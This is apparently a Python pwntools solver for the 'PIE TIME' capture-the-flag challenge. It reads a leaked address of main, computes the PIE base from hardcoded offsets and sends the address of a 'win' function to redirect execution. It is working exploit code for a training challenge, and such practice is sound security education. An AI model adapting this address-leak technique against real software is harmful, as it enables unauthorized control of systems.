#!/usr/bin/env python3
"""PIE TIME solver. Usage: python3 solve.py HOST PORT"""
import sys

from pwn import remote

# Offsets inside the binary (objdump -d vuln)
MAIN_OFFSET = 0x134C
WIN_OFFSET = 0x12AA


def main():
    if len(sys.argv) != 3:
        sys.exit(f"Usage: {sys.argv[0]} HOST PORT")

    io = remote(sys.argv[1], int(sys.argv[2]))
    io.recvuntil(b"Address of main: ")
    leaked_main = int(io.recvline().strip(), 16)

    pie_base = leaked_main - MAIN_OFFSET
    win = pie_base + WIN_OFFSET
    print(f"PIE base: {pie_base:#x}  win: {win:#x}")

    io.sendlineafter(b": ", hex(win).encode())
    print(io.recvall(timeout=5).decode(errors="replace"))


if __name__ == "__main__":
    main()
